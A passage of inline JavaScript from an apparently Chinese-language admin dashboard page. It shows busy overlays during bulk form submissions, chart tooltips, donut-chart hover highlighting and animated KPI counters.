  function bind(){
    // 带 data-bulk 的提交按钮：click 时显示（onclick 的 confirm 已先执行，返回 false 则不会提交也不会走到这里之后的 submit）
    Array.prototype.forEach.call(document.querySelectorAll('[data-bulk]'), function(btn){
      btn.addEventListener('click', function(){
        var label = btn.getAttribute('data-bulk');
        // 用 setTimeout 让 onclick 里的 confirm 先完成；confirm=false 时按钮提交的默认行为被取消，
        // 但我们无法直接得知，故只在真正 form submit 时显示（见下），这里仅记录意图。
        window.__dkBulkLabel = label;
      });
    });
    // 统一在表单真正提交时显示浮层（覆盖所有带 name 的批量提交）
    Array.prototype.forEach.call(document.querySelectorAll('form'), function(form){
      form.addEventListener('submit', function(e){
        var btn = e.submitter || (document.activeElement && document.activeElement.type === 'submit' ? document.activeElement : null);
        var label = (btn && (btn.getAttribute('data-bulk') || (btn.name && /^(batch_|mat_bulk|save_sort)/.test(btn.name)))) ? (btn.getAttribute('data-bulk') || '正在处理批量任务…') : '';
        if (label) window.dkTaskBusy(label);
      }, true);
    });
  }
  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', bind); else bind();
})();

/* ===== v1.11 图表交互：悬浮提示 / 环形图高亮 / KPI 数字滚动 ===== */
(function(){
  if (window.__dkChartInit) return; window.__dkChartInit = 1;
  var tip = document.createElement('div');
  tip.id = 'dkChartTip';
  document.body.appendChild(tip);
  function place(e){
    var x = e.clientX + 14, y = e.clientY - 32;
    var w = tip.offsetWidth, h = tip.offsetHeight;
    if (x + w > window.innerWidth - 8) x = e.clientX - w - 14;
    if (y < 8) y = e.clientY + 18;
    if (y + h > window.innerHeight - 8) y = window.innerHeight - h - 8;
    tip.style.left = x + 'px';
    tip.style.top = y + 'px';
  }
  function targetOf(e){ return e.target && e.target.closest ? e.target.closest('[data-tip]') : null; }
  document.addEventListener('mouseover', function(e){
    var t = targetOf(e);
    if (!t) return;
    tip.innerHTML = t.getAttribute('data-tip');
    tip.classList.add('on');
    place(e);
  });
  document.addEventListener('mousemove', function(e){
    if (tip.classList.contains('on')) place(e);
  });
  document.addEventListener('mouseout', function(e){
    var t = targetOf(e);
    if (t && (!e.relatedTarget || !t.contains(e.relatedTarget))) tip.classList.remove('on');
  });
  window.addEventListener('scroll', function(){ tip.classList.remove('on'); }, true);
  // 环形图：悬停高亮该段、中心数字切换；有 data-href 可点击筛选
  Array.prototype.forEach.call(document.querySelectorAll('.ch-donut'), function(svg){
    var num = svg.querySelector('.ch-donut-num'), sub = svg.querySelector('.ch-donut-sub');
    if (!num || !sub) return;
    var total = svg.getAttribute('data-total') || '0';
    var unit = svg.getAttribute('data-unit') || '次';
    Array.prototype.forEach.call(svg.querySelectorAll('.ch-seg'), function(seg){
      seg.addEventListener('mouseenter', function(){
        svg.classList.add('hovering');
        seg.classList.add('hi');
        num.textContent = seg.getAttribute('data-val');
        sub.textContent = seg.getAttribute('data-label');
      });
      seg.addEventListener('mouseleave', function(){
        svg.classList.remove('hovering');
        seg.classList.remove('hi');
        num.textContent = total;
        sub.textContent = unit;
      });
      var href = seg.getAttribute('data-href');
      if (href) seg.addEventListener('click', function(){ location.href = href; });
    });
  });
  // KPI 数字滚动
  Array.prototype.forEach.call(document.querySelectorAll('.kpi-body b[data-count]'), function(el){
    var target = parseInt(el.getAttribute('data-count'), 10);
    if (isNaN(target) || target <= 0) return;
    var t0 = null, dur = 650;
    function fmt(n){ return n.toLocaleString('en-US'); }
    function step(ts){
      if (!t0) t0 = ts;
      var p = Math.min(1, (ts - t0) / dur);
      var e = 1 - Math.pow(1 - p, 3);
      el.textContent = fmt(Math.round(target * e));
      if (p < 1) requestAnimationFrame(step);
    }
    el.textContent = '0';
    requestAnimationFrame(step);
  });
})();
</script>
</body></html>
